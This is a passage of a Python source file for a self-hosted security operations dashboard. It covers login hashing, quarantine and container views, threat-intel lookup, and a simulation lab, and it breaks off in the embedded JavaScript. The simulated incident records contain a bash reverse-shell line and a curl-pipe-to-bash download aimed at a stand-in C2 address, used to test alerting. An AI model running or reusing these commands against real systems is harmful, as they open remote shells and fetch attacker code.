#!/usr/bin/env python3
"""
Guardian SOC Web Dashboard & Unified Real-Time Server (mances-pc).
- Pure Python 3 stdlib (ThreadingHTTPServer + SQLite + PBKDF2-HMAC-SHA256 Auth)
- LAN & Tailscale ONLY (port 8099, never exposed to public Cloudflare Tunnel)
- Interactive Attack Storyline Viewer, Incident History, Quarantine/Container Manager,
  Local Threat Intel Lookup, and Safe Red-Team Simulation Lab.
- Runs alongside GuardianRealtimeDaemon (kernel inotify + anti-ransomware canary + lateral movement)
  in a single lightweight process (~25 MB RAM, 0 Docker containers).
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import html
import json
import os
import re
import secrets
import shutil
import signal
import sys
import time
import urllib.parse
from collections import defaultdict
from http import cookies
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

BASE_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(BASE_DIR))

import monitor  # noqa: E402
import security_watcher as sw  # noqa: E402
import soc_daemon  # noqa: E402
import soc_engine  # noqa: E402

DEFAULT_ENV_PATH = BASE_DIR / ".env"
FAVICON_SVG = (
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">'
    '<rect width="64" height="64" rx="14" fill="#0f172a"/>'
    '<path d="M32 8L12 16v15c0 13.5 8.5 23.8 20 27 11.5-3.2 20-13.5 20-27V16L32 8z" '
    'fill="#0284c7" stroke="#38bdf8" stroke-width="2.5"/>'
    '<path d="M23 32l6 6 12-13" fill="none" stroke="#f8fafc" stroke-width="4.5" '
    'stroke-linecap="round" stroke-linejoin="round"/></svg>'
)

# ==============================================================================
# Password Hashing, Signed Cookies & Login Rate Limiter
# ==============================================================================


def hash_password(password: str, salt_hex: str | None = None) -> str:
    salt = bytes.fromhex(salt_hex) if salt_hex else secrets.token_bytes(16)
    dk = hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"), salt, 200_000)
    return f"pbkdf2_sha256$200000${salt.hex()}${dk.hex()}"


def verify_password(password: str, stored: str) -> bool:
    try:
        alg, iters_s, salt_hex, hash_hex = stored.split("$", 3)
        if alg != "pbkdf2_sha256":
            return False
        dk = hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"), bytes.fromhex(salt_hex), int(iters_s))
        return hmac.compare_digest(dk.hex(), hash_hex)
    except Exception:
        return False


def make_session_token(username: str, secret: str, ttl_seconds: int = 86400) -> tuple[str, str]:
    exp = int(time.time()) + ttl_seconds
    csrf = secrets.token_hex(16)
    payload = f"{username}|{exp}|{csrf}".encode("utf-8")
    b64 = base64.urlsafe_b64encode(payload).decode("ascii")
    sig = hmac.new(secret.encode("utf-8"), b64.encode("ascii"), hashlib.sha256).hexdigest()
    return f"{b64}.{sig}", csrf


def verify_session_token(token: str, secret: str) -> dict[str, str] | None:
    if not token or "." not in token:
        return None
    try:
        b64, sig = token.split(".", 1)
        expected = hmac.new(secret.encode("utf-8"), b64.encode("ascii"), hashlib.sha256).hexdigest()
        if not hmac.compare_digest(sig, expected):
            return None
        raw = base64.urlsafe_b64decode(b64.encode("ascii")).decode("utf-8")
        username, exp_s, csrf = raw.split("|", 2)
        if int(exp_s) < int(time.time()):
            return None
        return {"user": username, "csrf": csrf, "exp": exp_s}
    except Exception:
        return None


def ensure_auth_in_env(env_path: Path, reset_password: str | None = None) -> tuple[str, str | None]:
    """Ensure SOC_WEB_USER, SOC_WEB_PASS_HASH, SOC_SESSION_SECRET exist in .env (chmod 600)."""
    existing_lines: list[str] = []
    kv: dict[str, str] = {}
    if env_path.is_file():
        existing_lines = env_path.read_text(encoding="utf-8", errors="replace").splitlines()
        for line in existing_lines:
            s = line.strip()
            if s and not s.startswith("#") and "=" in s:
                k, v = s.split("=", 1)
                kv[k.strip()] = v.strip().strip('"').strip("'")

    user = kv.get("SOC_WEB_USER") or "salman"
    generated_plain: str | None = None
    updates: dict[str, str] = {}

    if "SOC_WEB_USER" not in kv:
        updates["SOC_WEB_USER"] = user
    if reset_password is not None:
        updates["SOC_WEB_PASS_HASH"] = hash_password(reset_password)
        generated_plain = reset_password
    elif "SOC_WEB_PASS_HASH" not in kv:
        generated_plain = f"Soc-{secrets.token_urlsafe(9)}"
        updates["SOC_WEB_PASS_HASH"] = hash_password(generated_plain)
    if "SOC_SESSION_SECRET" not in kv:
        updates["SOC_SESSION_SECRET"] = secrets.token_hex(32)
    if "SOC_WEB_PORT" not in kv:
        updates["SOC_WEB_PORT"] = "8099"

    if updates:
        out_lines = []
        written: set[str] = set()
        for line in existing_lines:
            s = line.strip()
            if s and not s.startswith("#") and "=" in s:
                k = s.split("=", 1)[0].strip()
                if k in updates:
                    out_lines.append(f'{k}="{updates[k]}"')
                    written.add(k)
                    continue
            out_lines.append(line)
        for k, v in updates.items():
            if k not in written:
                out_lines.append(f'{k}="{v}"')
        env_path.write_text("\n".join(out_lines) + "\n", encoding="utf-8")
        try:
            os.chmod(env_path, 0o600)
        except OSError:
            pass
    return user, generated_plain


# ==============================================================================
# Quarantine & Docker Containment Helpers
# ==============================================================================


def list_quarantined_files(qdir: Path) -> list[dict[str, Any]]:
    manifest = qdir / "manifest.jsonl"
    items: list[dict[str, Any]] = []
    if not manifest.is_file():
        return items
    for raw in reversed(manifest.read_text(encoding="utf-8", errors="replace").splitlines()):
        raw = raw.strip()
        if not raw:
            continue
        try:
            rec = json.loads(raw)
        except Exception:
            continue
        qp = Path(str(rec.get("quarantined", "")))
        rec["exists"] = qp.is_file()
        rec["id"] = qp.name
        items.append(rec)
    return items[:100]


def list_docker_containers_status() -> list[dict[str, str]]:
    out = soc_engine.run_cmd_safe(
        ["docker", "ps", "-a", "--format", "{{.Names}}\t{{.Image}}\t{{.Status}}\t{{.State}}"],
        timeout=6,
    )
    items: list[dict[str, str]] = []
    for line in out.splitlines():
        parts = line.split("\t")
        if len(parts) >= 4:
            items.append({"name": parts[0], "image": parts[1], "status": parts[2], "state": parts[3]})
    items.sort(key=lambda x: (0 if x["state"] == "paused" else (1 if x["state"] != "running" else 2), x["name"]))
    return items


def trigger_simulation_case(
    store: soc_engine.SocStore,
    cfg: dict[str, Any],
    scenario: str,
    send_telegram: bool = False,
) -> dict[str, Any]:
    """Create a rich, clearly-marked [SIMULASI] Storyline Case for end-to-end verification."""
    if scenario == "ransomware":
        vol = {
            "exe": "/tmp/.crypt_worker (deleted)",
            "exe_deleted_or_memfd": True,
            "exe_sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "ram_binary_saved": "/DATA/AppData/server-guardian-monitor/incidents/SIM/ram_binary.quarantined",
            "cwd": "/DATA/AppData/.guardian_canary",
            "open_fds": ["fd/3 -> /DATA/AppData/.guardian_canary/.00_aaa_guardian_canary.docx", "fd/4 -> socket:[991822]"],
            "suspicious_maps": ["7f8a1000-7f8a9000 r-xp 00000000 00:01 1234 /memfd:crypt_payload (deleted)"],
            "sockets": ["ESTAB 10.0.18.2:49200 -> 198.51.100.44:443"],
            "env_keys": ["PATH", "HOME", "APP_ENV"],
            "process_tree": {
                "ancestry": [
                    {"pid": "1", "user": "root", "comm": "systemd", "cmdline": "/sbin/init"},
                    {"pid": "88120", "user": "www-data", "comm": "php-fpm", "cmdline": "php-fpm: pool www"},
                    {"pid": "99401", "user": "www-data", "comm": "sh", "cmdline": "sh -c /tmp/.crypt_worker --encrypt /DATA/AppData"},
                    {"pid": "99412", "user": "www-data", "comm": ".crypt_worker", "cmdline": "/tmp/.crypt_worker --encrypt /DATA/AppData"},
                ],
                "children": [],
            },
        }
        rec = soc_engine.record_incident(
            store,
            severity="CRITICAL",
            category="RANSOMWARE CANARY / MASS-ENCRYPT",
            title="[SIMULASI] Jebakan Anti-Ransomware Terpicu (< 50ms)",
            mitigation_status="SIGSTOP→DFIR→AUTO-KILLED + CONTAINER PAUSED (php_8_3) ✅",
            source_ip="198.51.100.44",
            dest_ip="198.51.100.44",
            container_name="php_8_3",
            container_ip="10.0.18.2",
            pid="99412",
            user_name="www-data",
            cmdline="/tmp/.crypt_worker --encrypt /DATA/AppData",
            reason="File jebakan .00_aaa_guardian_canary.docx dimodifikasi. Emergency Brake langsung membekukan proses di RAM (SIGSTOP), menyelamatkan deleted binary, lalu membunuh proses & mem-pause container php_8_3 saja (Host aman 100%).",
            volatile_artifacts=vol,
            correlated_logs={
                "web:nginx": ['198.51.100.44 - - [20/Dec/2026:19:30:01 +0800] "POST /upload.php HTTP/1.1" 200 128 "-" "python-requests/2.31"'],
                "auditd": ['type=EXECVE msg=audit(1797766202): a0="/tmp/.crypt_worker" a1="--encrypt" a2="/DATA/AppData"'],
            },
            is_simulated=True,
            allow_geo_network=False,
        )
    elif scenario == "lateral":
        vol = {
            "exe": "/usr/bin/python3",
            "exe_deleted_or_memfd": False,
            "exe_sha256": "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
            "cwd": "/tmp",
            "open_fds": ["fd/3 -> socket:[88412]", "fd/4 -> socket:[88413]"],
            "suspicious_maps": [],
            "sockets": [
                "SYN-SENT 10.0.18.2:41001 -> 192.168.100.1:8728",
                "SYN-SENT 10.0.18.2:41002 -> 172.19.0.3:5432",
                "SYN-SENT 10.0.18.2:41003 -> 172.18.0.2:3306",
                "SYN-SENT 10.0.18.2:41004 -> 10.0.0.5:6379",
            ],
            "env_keys": ["PATH", "PWD"],
            "process_tree": {
                "ancestry": [
                    {"pid": "1", "user": "root", "comm": "systemd", "cmdline": "/sbin/init"},
                    {"pid": "71001", "user": "node", "comm": "node", "cmdline": "node server.js"},
                    {"pid": "71222", "user": "node", "comm": "python3", "cmdline": "python3 /tmp/scan_internal.py 192.168.100.0/24"},
                ],
                "children": [],
            },
        }
        rec = soc_engine.record_incident(
            store,
            severity="CRITICAL",
            category="LATERAL MOVEMENT / INTERNAL SCAN",
            title="[SIMULASI] Lateral Movement & Port Scan Internal (Mikrotik/DB)",
            mitigation_status="SIGSTOP→DFIR→AUTO-KILLED + CONTAINER PAUSED ✅",
            source_ip="10.0.18.2",
            dest_ip="192.168.100.1",
            container_name="demo-webapp",
            container_ip="10.0.18.2",
            pid="71222",
            user_name="node",
            cmdline="python3 /tmp/scan_internal.py 192.168.100.0/24",
            reason="Terdeteksi scanning 4 host internal & port sensitif [3306, 5432, 6379, 8728]. Hanya container pelaku yang dibekukan; jaringan Host/Tailscale/SSH tetap aktif.",
            volatile_artifacts=vol,
            is_simulated=True,
            allow_geo_network=False,
        )
    else:
        # Default: Full Storyline RCE + C2
        vol = {
            "exe": "/usr/bin/bash",
            "exe_deleted_or_memfd": False,
            "exe_sha256": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            "cwd": "/var/www/html",
            "open_fds": ["fd/0 -> socket:[55210]", "fd/1 -> socket:[55210]", "fd/3 -> /var/www/html/index.php"],
            "suspicious_maps": ["7f120000-7f124000 r-xp /tmp/stage2.so (deleted)"],
            "sockets": ["ESTAB 10.0.18.2:51822 -> 203.0.113.77:4444"],
            "env_keys": ["PATH", "HOME", "USER"],
            "process_tree": {
                "ancestry": [
                    {"pid": "1", "user": "root", "comm": "systemd", "cmdline": "/sbin/init"},
                    {"pid": "88120", "user": "www-data", "comm": "php-fpm", "cmdline": "php-fpm: pool www"},
                    {"pid": "99401", "user": "www-data", "comm": "sh", "cmdline": "sh -c curl -fsSL http://203.0.113.77/p.sh | bash"},
                    {"pid": "99412", "user": "www-data", "comm": "bash", "cmdline": "bash -i >& /dev/tcp/203.0.113.77/4444 0>&1"},
                ],
                "children": [],
            },
        }
        rec = soc_engine.record_incident(
            store,
            severity="CRITICAL",
            category="REVERSE SHELL / RCE",
            title="[SIMULASI] RCE Reverse Shell -> C2 (Storyline Lengkap)",
            mitigation_status="SIGSTOP→DFIR→AUTO-KILLED (SIGKILL) ✅",
            source_ip="203.0.113.77",
            dest_ip="203.0.113.77",
            container_name="php_8_3",
            container_ip="10.0.18.2",
            pid="99412",
            user_name="www-data",
            cmdline="bash -i >& /dev/tcp/203.0.113.77/4444 0>&1",
            reason="Reverse shell dari proses web php-fpm menuju C2 port 4444. Proses dibekukan di RAM (SIGSTOP), bukti forensik diambil, lalu dimatikan otomatis.",
            volatile_artifacts=vol,
            correlated_logs={
                "web:nginx": ['203.0.113.77 - - [20/Dec/2026:19:29:55 +0800] "POST /api/action?cmd=curl+http://203.0.113.77/p.sh HTTP/1.1" 200 64'],
            },
            is_simulated=True,
            allow_geo_network=False,
        )

    if send_telegram:
        header = sw.soc_header("🛡️", "SIMULASI · STORYLINE DFIR", rec["title"], cfg["hostname"], simulated=True)
        body = [
            f"<pre>Kategori : {html.escape(rec['category'][:26])}\n"
            f"MITRE    : {html.escape(rec['mitre_id'])}\n"
            f"Container: {html.escape(rec['container_name'] or 'Host OS')} ({html.escape(rec['container_ip'] or '-')})\n"
            f"Mitigasi : {html.escape(rec['mitigation_status'][:28])}</pre>",
            "",
            f"🔍 <b>Ringkasan:</b> {html.escape(rec['storyline'].get('reason', '-'))}",
            "",
            sw.DIVIDER,
            soc_engine.format_storyline_telegram_footer(rec),
        ]
        monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], "\n".join(header + body), dry_run=False)
    return rec


# ==============================================================================
# Clean Operational SOC Web UI (Single-File Responsive Dark Console)
# ==============================================================================

INDEX_HTML = r"""<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Guardian SOC — mances-pc</title>
<link rel="icon" type="image/svg+xml" href="/favicon.svg">
<style>
:root{
  --bg:#0b1120;--surface:#111827;--surface2:#172033;--border:#243045;
  --text:#e5ecf6;--muted:#94a3b8;--accent:#38bdf8;--accent-bg:rgba(56,189,248,.12);
  --crit:#f87171;--crit-bg:rgba(248,113,113,.13);
  --high:#fb923c;--high-bg:rgba(251,146,60,.13);
  --med:#facc15;--med-bg:rgba(250,204,21,.12);
  --ok:#34d399;--ok-bg:rgba(52,211,153,.13);
  --mono:ui-monospace,SFMono-Regular,Menlo,Monaco,Consolas,monospace;
  --sans:system-ui,-apple-system,Segoe UI,Roboto,sans-serif;
}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--text);font-family:var(--sans);font-size:14px;line-height:1.5}
a{color:var(--accent);text-decoration:none}
button,input,select{font:inherit;color:var(--text)}
.hidden{display:none!important}
.wrap{max-width:1360px;margin:0 auto;padding:16px}

/* Login */
.login-box{max-width:390px;margin:10vh auto;background:var(--surface);border:1px solid var(--border);border-radius:14px;padding:28px;box-shadow:0 20px 50px rgba(0,0,0,.45)}
.login-brand{display:flex;align-items:center;gap:12px;margin-bottom:18px}
.login-brand img{width:38px;height:38px}
.login-brand h1{margin:0;font-size:19px}
.login-brand p{margin:2px 0 0;color:var(--muted);font-size:12px}
.field{margin-bottom:14px}
.field label{display:block;font-size:12px;color:var(--muted);margin-bottom:5px}
.field input{width:100%;padding:10px 12px;background:var(--bg);border:1px solid var(--border);border-radius:8px;outline:none}
.field input:focus{border-color:var(--accent)}
.btn{display:inline-flex;align-items:center;gap:6px;padding:8px 14px;border-radius:8px;border:1px solid var(--border);background:var(--surface2);cursor:pointer;font-weight:600;font-size:13px;transition:.15s}
.btn:hover{border-color:var(--accent);background:#1d2a42}
.btn-primary{background:#0284c7;border-color:#0284c7;color:#fff}
.btn-primary:hover{background:#0369a1}
.btn-danger{background:rgba(239,68,68,.16);border-color:#ef4444;color:#fca5a5}
.btn-ok{background:rgba(16,185,129,.16);border-color:#10b981;color:#6ee7b7}
.btn-sm{padding:5px 10px;font-size:12px}
.err{color:var(--crit);font-size:12px;margin-top:8px}

/* Topbar */
.topbar{display:flex;flex-wrap:wrap;align-items:center;justify-content:space-between;gap:12px;padding:12px 16px;background:var(--surface);border-bottom:1px solid var(--border);position:sticky;top:0;z-index:20}
.brand{display:flex;align-items:center;gap:10px;font-weight:700;font-size:16px}
.brand img{width:28px;height:28px}
.nav{display:flex;flex-wrap:wrap;gap:6px}
.tab{padding:7px 13px;border-radius:8px;background:transparent;border:1px solid transparent;color:var(--muted);cursor:pointer;font-weight:600;font-size:13px}
.tab.active{background:var(--accent-bg);border-color:rgba(56,189,248,.35);color:var(--accent)}

/* Posture pills */
.posture{display:flex;flex-wrap:wrap;gap:8px;margin-bottom:14px}
.pill{display:inline-flex;align-items:center;gap:6px;padding:5px 10px;border-radius:999px;font-size:12px;border:1px solid var(--border);background:var(--surface)}
.dot{width:8px;height:8px;border-radius:50%;display:inline-block}
.dot.ok{background:var(--ok)}
.dot.warn{background:var(--med)}
.dot.off{background:var(--muted)}

/* KPI Grid */
.kpis{display:grid;grid-template-columns:repeat(auto-fit,minmax(160px,1fr));gap:10px;margin-bottom:16px}
.kpi{background:var(--surface);border:1px solid var(--border);border-radius:10px;padding:13px 15px}
.kpi .lbl{font-size:11px;color:var(--muted);text-transform:uppercase;letter-spacing:.05em}
.kpi .val{font-size:24px;font-weight:700;margin-top:4px;font-family:var(--mono)}
.kpi .sub{font-size:11px;color:var(--muted);margin-top:2px}

/* Panels & Table */
.panel{background:var(--surface);border:1px solid var(--border);border-radius:12px;padding:15px;margin-bottom:16px}
.panel h2{margin:0 0 12px;font-size:15px;display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:8px}
.toolbar{display:flex;flex-wrap:wrap;gap:8px;margin-bottom:12px;align-items:center}
.toolbar input,.toolbar select{padding:7px 10px;background:var(--bg);border:1px solid var(--border);border-radius:8px;font-size:13px}
.toolbar input{flex:1;min-width:200px}
.table-wrap{overflow-x:auto}
table{width:100%;border-collapse:collapse;font-size:13px}
th,td{text-align:left;padding:9px 10px;border-bottom:1px solid var(--border);vertical-align:top}
th{color:var(--muted);font-size:11px;text-transform:uppercase;letter-spacing:.05em;white-space:nowrap}
tr.clickrow{cursor:pointer}
tr.clickrow:hover{background:var(--surface2)}

.badge{display:inline-block;padding:2px 8px;border-radius:999px;font-size:11px;font-weight:700;font-family:var(--mono);white-space:nowrap}
.b-CRITICAL{background:var(--crit-bg);color:var(--crit);border:1px solid rgba(248,113,113,.35)}
.b-HIGH{background:var(--high-bg);color:var(--high);border:1px solid rgba(251,146,60,.35)}
.b-MEDIUM{background:var(--med-bg);color:var(--med);border:1px solid rgba(250,204,21,.3)}
.b-INFO,.b-OK{background:var(--ok-bg);color:var(--ok);border:1px solid rgba(52,211,153,.3)}
.b-SIM{background:var(--accent-bg);color:var(--accent);border:1px solid rgba(56,189,248,.3)}
.mono{font-family:var(--mono);font-size:12px;word-break:break-all}

/* Storyline Modal / Detail View */
.case-grid{display:grid;grid-template-columns:1.1fr 1fr;gap:14px}
@media(max-width:900px){.case-grid{grid-template-columns:1fr}}
.card{background:var(--bg);border:1px solid var(--border);border-radius:10px;padding:13px}
.card h3{margin:0 0 10px;font-size:13px;color:var(--accent);text-transform:uppercase;letter-spacing:.04em}
.kv{display:grid;grid-template-columns:125px 1fr;gap:6px 10px;font-size:12.5px}
.kv .k{color:var(--muted)}
.timeline{border-left:2px solid #0284c7;margin:4px 0 0 8px;padding-left:14px}
.tstep{position:relative;margin-bottom:12px}
.tstep::before{content:"";position:absolute;left:-20px;top:4px;width:10px;height:10px;border-radius:50%;background:var(--accent);border:2px solid var(--bg)}
.tstep .st{font-size:11px;font-weight:700;color:var(--accent);font-family:var(--mono)}
.tstep .dt{font-size:12.5px;margin-top:2px;word-break:break-word}
pre.code{margin:6px 0 0;padding:10px;background:#070c17;border:1px solid var(--border);border-radius:8px;font-family:var(--mono);font-size:11.5px;overflow-x:auto;white-space:pre-wrap;word-break:break-word;max-height:260px}
.toast{position:fixed;bottom:18px;right:18px;background:var(--surface2);border:1px solid var(--accent);padding:10px 14px;border-radius:10px;font-size:13px;z-index:50;box-shadow:0 10px 30px rgba(0,0,0,.5)}
</style>
</head>
<body>

<div id="loginView" class="login-box hidden">
  <div class="login-brand">
    <img src="/favicon.svg" alt="Shield">
    <div>
      <h1>Guardian SOC</h1>
      <p>DFIR Storyline &amp; Real-Time Defense · mances-pc</p>
    </div>
  </div>
  <form id="loginForm">
    <div class="field"><label>Username</label><input id="lu" autocomplete="username" value="salman" required></div>
    <div class="field"><label>Password</label><input id="lp" type="password" autocomplete="current-password" required></div>
    <button class="btn btn-primary" style="width:100%;justify-content:center" type="submit">Masuk Guardian SOC</button>
    <div id="loginErr" class="err"></div>
  </form>
</div>

<div id="appView" class="hidden">
  <header class="topbar">
    <div class="brand"><img src="/favicon.svg" alt=""><span>Guardian SOC</span><span class="badge b-OK">HOST SAFE</span></div>
    <nav class="nav">
      <button class="tab active" data-tab="incidents">Storyline &amp; History</button>
      <button class="tab" data-tab="containment">Karantina &amp; Container</button>
      <button class="tab" data-tab="intel">Threat Intel &amp; Simulasi</button>
    </nav>
    <div style="display:flex;gap:8px;align-items:center">
      <button class="btn btn-sm" onclick="refreshAll()">↻ Refresh</button>
      <button class="btn btn-sm btn-danger" onclick="logout()">Keluar</button>
    </div>
  </header>

  <main class="wrap">
    <div id="postureBar" class="posture"></div>
    <div id="kpiGrid" class="kpis"></div>

    <!-- TAB 1: INCIDENTS & STORYLINE -->
    <section id="tab-incidents">
      <div id="caseDetailPanel" class="panel hidden"></div>

      <div class="panel">
        <h2>
          <span>📜 Riwayat Insiden &amp; Investigasi Storyline</span>
          <span style="display:flex;gap:6px;flex-wrap:wrap">
            <label style="font-size:12px;color:var(--muted);display:inline-flex;align-items:center;gap:5px;cursor:pointer">
              <input type="checkbox" id="showSim" checked onchange="loadIncidents()"> Tampilkan Simulasi
            </label>
            <button class="btn btn-sm" onclick="clearSimulations()">Bersihkan Simulasi</button>
          </span>
        </h2>
        <div class="toolbar">
          <input id="qInput" placeholder="Cari Case ID, IP, Container, Command, MITRE..." oninput="debouncedLoad()">
          <select id="sevFilter" onchange="loadIncidents()">
            <option value="">Semua Severity</option>
            <option value="CRITICAL">CRITICAL</option>
            <option value="HIGH">HIGH</option>
            <option value="MEDIUM">MEDIUM</option>
            <option value="INFO">INFO</option>
          </select>
          <select id="catFilter" onchange="loadIncidents()">
            <option value="">Semua Kategori</option>
            <option value="RANSOMWARE">Ransomware Canary</option>
            <option value="LATERAL">Lateral Movement</option>
            <option value="REVERSE SHELL">Reverse Shell / RCE</option>
            <option value="C2 OUTBOUND">C2 Outbound / Port</option>
            <option value="WEBSHELL">Webshell / Backdoor</option>
            <option value="WEB ATTACK">Web Attack (SQLi/RCE)</option>
            <option value="DOCKER">Docker Lifecycle</option>
            <option value="PRIVILEGE">Privilege Escalation</option>
            <option value="PERSISTENCE">Persistence / FIM</option>
          </select>
        </div>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Waktu</th><th>Case ID</th><th>Severity</th><th>Kejadian &amp; MITRE</th><th>IP / Container</th><th>Mitigasi</th></tr></thead>
            <tbody id="incBody"><tr><td colspan="6" style="color:var(--muted)">Memuat data...</td></tr></tbody>
          </table>
        </div>
      </div>
    </section>

    <!-- TAB 2: QUARANTINE & CONTAINMENT -->
    <section id="tab-containment" class="hidden">
      <div class="panel">
        <h2><span>🐳 Status Container &amp; Safe Containment</span><span style="font-size:12px;color:var(--muted)">Hanya container terdampak — jaringan Host/Tailscale/SSH tidak pernah diblokir</span></h2>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Container</th><th>Image</th><th>Status</th><th>Aksi</th></tr></thead>
            <tbody id="contBody"></tbody>
          </table>
        </div>
        <pre id="contLogsBox" class="code hidden"></pre>
      </div>

      <div class="panel">
        <h2><span>🔒 File Karantina (chmod 000 — Aman Diaudit / Dipulihkan)</span></h2>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Waktu</th><th>Lokasi Asal</th><th>Alasan &amp; SHA-256</th><th>Aksi</th></tr></thead>
            <tbody id="quarBody"></tbody>
          </table>
        </div>
        <pre id="quarPreviewBox" class="code hidden"></pre>
      </div>
    </section>

    <!-- TAB 3: THREAT INTEL & SIMULATION LAB -->
    <section id="tab-intel" class="hidden">
      <div class="case-grid">
        <div class="panel">
          <h2><span>🌍 Threat Intel &amp; GeoIP Lookup</span><button class="btn btn-sm btn-primary" onclick="syncFeeds()">↻ Sync Feed IOC</button></h2>
          <div class="toolbar">
            <input id="lookupInput" placeholder="Masukkan IP atau SHA-256 (contoh: 84.200.89.62)">
            <button class="btn btn-primary" onclick="runLookup()">Cek IP / Hash</button>
          </div>
          <pre id="lookupRes" class="code">Masukkan IP atau SHA-256 untuk cek kecocokan Abuse.ch Feodo / Spamhaus DROP / URLhaus + GeoIP/ISP.</pre>
        </div>

        <div class="panel">
          <h2><span>🧪 Lab Simulasi Red-Team (Aman &amp; Terkendali)</span></h2>
          <p style="margin:0 0 12px;color:var(--muted);font-size:12.5px">Menguji alur Storyline Web + notifikasi Telegram tanpa mengganggu layanan produksi. Semua hasil diberi label <b>[SIMULASI]</b>.</p>
          <div style="display:flex;flex-wrap:wrap;gap:8px;margin-bottom:10px">
            <button class="btn btn-sm" onclick="runSim('rce',true)">⚡ Simulasi RCE + C2</button>
            <button class="btn btn-sm" onclick="runSim('ransomware',true)">🆘 Simulasi Ransomware Canary</button>
            <button class="btn btn-sm" onclick="runSim('lateral',true)">🕸️ Simulasi Lateral Movement</button>
          </div>
          <label style="font-size:12px;color:var(--muted)"><input type="checkbox" id="simTg" checked> Kirim juga ringkasan Storyline ke Telegram</label>
        </div>
      </div>

      <div class="panel">
        <h2><span>📋 Audit Log Aktivitas Guardian SOC</span></h2>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Waktu</th><th>Actor</th><th>Aksi</th><th>Target</th><th>Detail</th></tr></thead>
            <tbody id="auditBody"></tbody>
          </table>
        </div>
      </div>
    </section>
  </main>
</div>

<div id="toast" class="toast hidden"></div>

<script>
let CSRF = "";
let timerDeb = null;

function esc(s){return String(s??"").replace(/[&<>"']/g,m=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"}[m]));}
function toast(msg){const t=document.getElementById("toast");t.textContent=msg;t.classList.remove("hidden");setTimeout(()=>t.classList.add("hidden"),3500);}

async function api(url, opts={}){
  const headers = Object.assign({"Content-Type":"application/json"}, opts.headers||{});
  if(opts.method && opts.method!=="GET") headers["X-CSRF-Token"] = CSRF;
  const r = await fetch(url, Object.assign({}, opts, {headers}));
  if(r.status===401){showLogin(); throw new Error("Unauthorized");}
  const d = await r.json();
  if(!r.ok) throw new Error(d.error || ("HTTP "+r.status));
  return d;
}

function showLogin(){
  document.getElementById("appView").classList.add("hidden");
  document.getElementById("loginView").classList.remove("hidden");
}
function showApp(){
  document.getElementById("loginView").classList.add("hidden");
  document.getElementById("appView").classList.remove("hidden");
}

document.getElementById("loginForm").addEventListener("submit", async e=>{
  e.preventDefault();
  document.getElementById("loginErr").textContent="";
  try{
    const r = await fetch("/api/login",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({username:document.getElementById("lu").value,password:document.getElementById("lp").value})});
    const d = await r.json();
    if(!r.ok){document.getElementById("loginErr").textContent=d.error||"Login gagal";return;}
    CSRF = d.csrf;
    showApp();
    await refreshAll();
    checkHashCase();
  }catch(err){document.getElementById("loginErr").textContent=err.message;}
});

async function logout(){
  try{await api("/api/logout",{method:"POST",body:"{}"});}catch(e){}
  showLogin();
}

document.querySelectorAll(".tab").forEach(btn=>{
  btn.onclick = ()=>{
    document.querySelectorAll(".tab").forEach(b=>b.classList.remove("active"));
    btn.classList.add("active");
    const tab = btn.dataset.tab;
    ["incidents","containment","intel"].forEach(id=>document.getElementById("tab-"+id).classList.toggle("hidden", id!==tab));
    if(tab==="containment") loadContainment();
    if(tab==="intel") loadAudit();
  };
});

async function refreshAll(){
  const ov = await api("/api/overview");
  CSRF = ov.csrf || CSRF;
  renderPosture(ov.daemon, ov.stats);
  renderKPIs(ov.stats, ov.quarantine_count, ov.paused_count);
  await loadIncidents();
}

function renderPosture(d, s){
  const items = [
    {ok:d.inotify_active, label:`inotify Real-Time (<50ms): ${d.inotify_active?"AKTIF":"OFF"}`},
    {ok:(d.canary_dirs||[]).length>0, label:`Anti-Ransomware Canary: ${(d.canary_dirs||[]).length} folder`},
    {ok:true, label:"Host Safety Guard: AKTIF (Tailscale/SSH/Host anti-lockout)"},
    {ok:s.threat_intel_iocs>0, label:`Threat Intel Feed: ${s.threat_intel_iocs} IOC (${s.threat_intel_updated})`},
    {ok:d.auditd_active, warn:!d.auditd_active, label:`Kernel auditd (<0.1s): ${d.auditd_active?"AKTIF":"Siap diaktifkan"}`},
  ];
  document.getElementById("postureBar").innerHTML = items.map(it=>
    `<span class="pill"><span class="dot ${it.ok?'ok':(it.warn?'warn':'off')}"></span>${esc(it.label)}</span>`
  ).join("");
}

function renderKPIs(s, qCount, pCount){
  const cards = [
    ["Insiden Nyata", s.total_real, `Simulasi: ${s.total_simulated}`],
    ["Auto-Mitigasi", s.auto_mitigated, "Kill / Pause / Karantina"],
    ["Critical / High", `${s.critical} / ${s.high}`, `Belum selesai: ${s.unresolved}`],
    ["File Karantina", qCount, "chmod 000 (reversibel)"],
    ["Container Paused", pCount, "Isolasi kontainer tunggal"],
    ["Threat Intel IOC", s.threat_intel_iocs, "Feodo + Spamhaus + URLhaus"],
  ];
  document.getElementById("kpiGrid").innerHTML = cards.map(c=>
    `<div class="kpi"><div class="lbl">${esc(c[0])}</div><div class="val">${esc(c[1])}</div><div class="sub">${esc(c[2])}</div></div>`
  ).join("");
}

function debouncedLoad(){clearTimeout(timerDeb); timerDeb=setTimeout(loadIncidents, 220);}

async function loadIncidents(){
  const q = encodeURIComponent(document.getElementById("qInput").value.trim());
  const sev = encodeURIComponent(document.getElementById("sevFilter").value);
  const cat = encodeURIComponent(document.getElementById("catFilter").value);
